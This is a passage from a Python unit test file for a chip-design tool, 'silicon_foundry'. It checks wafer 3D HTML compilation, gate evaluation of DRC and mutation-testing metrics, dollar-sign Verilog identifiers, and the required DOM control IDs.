            s_top_poly48 = ln_gds47[:-8] + bytes(top_p_rec48) + ln_gds47[-8:]
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(ln_vp47, s_top_poly48)

            trunc_nid_vp48 = _cp46.deepcopy(ln_vp47)
            trunc_nid_vp48["gate_dag"]["max_net_id"] = 2
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(trunc_nid_vp48, ln_gds47)

            from silicon_foundry.foundry import _safe_inline_json, generate_default_stimulus_vectors

            vecs64_48 = generate_default_stimulus_vectors({"inputs": [{"name": "x", "width": 64}]}, 2)
            ser64_48 = json.loads(_safe_inline_json(vecs64_48))
            self.assertEqual(ser64_48[1]["x"], "18446744073709551615")

            # 23) [Round-49] `drc_status: "failed"`, `mutant_survived: true`, `vvp.unverified: true`,
            #     `mutants: 1 / killed_mutants: 2`, `x$ - y$ - z` carry, `btnStepVec` DOM ID check, and DFF-last `topo` rejection!
            for raw_j49 in (
                '{"drc_status":"failed"}',
                '{"mutant_survived":true}',
                '{"vvp":{"unverified":true}}',
                '{"mutants":1,"killed_mutants":2}',
                '{"sv_source":"module m #(parameter N=8)(input [N-1:0] x$,y$,z,output wire [N-1:0] d=x$-y$-z);endmodule"}',
            ):
                p49 = subprocess.run(
                    [sys.executable, "-B", "-m", "silicon_foundry", "gate", "--metrics", "/dev/stdin"],
                    input=raw_j49,
                    cwd=str(ROOT),
                    capture_output=True,
                    text=True,
                )
                self.assertEqual(p49.returncode, 2, f"{raw_j49} -> {p49.stdout}")
                self.assertFalse(json.loads(p49.stdout)["passed"], raw_j49)

            self.assertFalse(verify_wafer_3d_html(clean_w47.replace('id="btnStepVec"', "", 1))["passed"])

            tt_vp49 = json.loads((m3_dies / "tt_um_silicon_ai_view.json").read_text(encoding="utf-8"))
            tt_gds49 = (m3_dies / "tt_um_silicon_ai.gds").read_bytes()
            tt_vp49["gate_dag"]["topo"].sort(key=tt_vp49["gate_dag"]["dff_cells"].__contains__)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(tt_vp49, tt_gds49)

    def test_metric_evidence_and_legal_dollar_identifiers(self) -> None:
        from silicon_foundry import evaluate_silicon_gate

        for bad in (
            {}, {"mutant": "m", "status": "killed", "vvp_status": "failed"},
            {"mutant_killed": True, "mutant_unverified": True}, {"gate_passed": False},
            {"vvp": {"errors": 1}}, {"vvp": {"failures": 2}}, {"vvp": {"ok": False}},
            {"drc": {"errors": ["short"]}}, {"mutants": [{"killed": True, "vvp_status": "failed"}]},
        ):
            with self.subTest(report=bad):
                self.assertFalse(evaluate_silicon_gate(metrics=bad)["passed"])
        for good in (
            {"mutants": [{"status": "killed", "mismatch_count": 1}]},
            {"mutants": [{"killed": True, "mismatches": 1}]},
            {"vvp": {"errors": 0, "failures": 0, "ok": True}},
        ):
            self.assertTrue(evaluate_silicon_gate(metrics=good)["passed"], good)
        sv = "module m(input x$mode,y$,output wire q$); assign q$ = x$mode & y$; endmodule"
        self.assertTrue(diagnose_silicon_bottleneck(sv)["passed"])

    def test_wafer_control_contract(self) -> None:
        from silicon_foundry.foundry import _WAFER_DOM_TAGS

        doc = Path(self.demo_report["cmos130_tapeout"]["paths"]["wafer_3d_html"]).read_text()
        self.assertEqual(len(_WAFER_DOM_TAGS), 17)
        for control in _WAFER_DOM_TAGS:
            with self.subTest(control=control):
                self.assertEqual(doc.count(f'id="{control}"'), 1)
                broken = doc.replace(f'id="{control}"', '', 1)
                self.assertFalse(verify_wafer_3d_html(broken)["passed"])
        for attr in ("disabled", "hidden"):
            broken = doc.replace('id="btnStepVec"', f'id="btnStepVec" {attr}', 1)
            self.assertFalse(verify_wafer_3d_html(broken)["passed"])


if __name__ == "__main__":
    unittest.main()
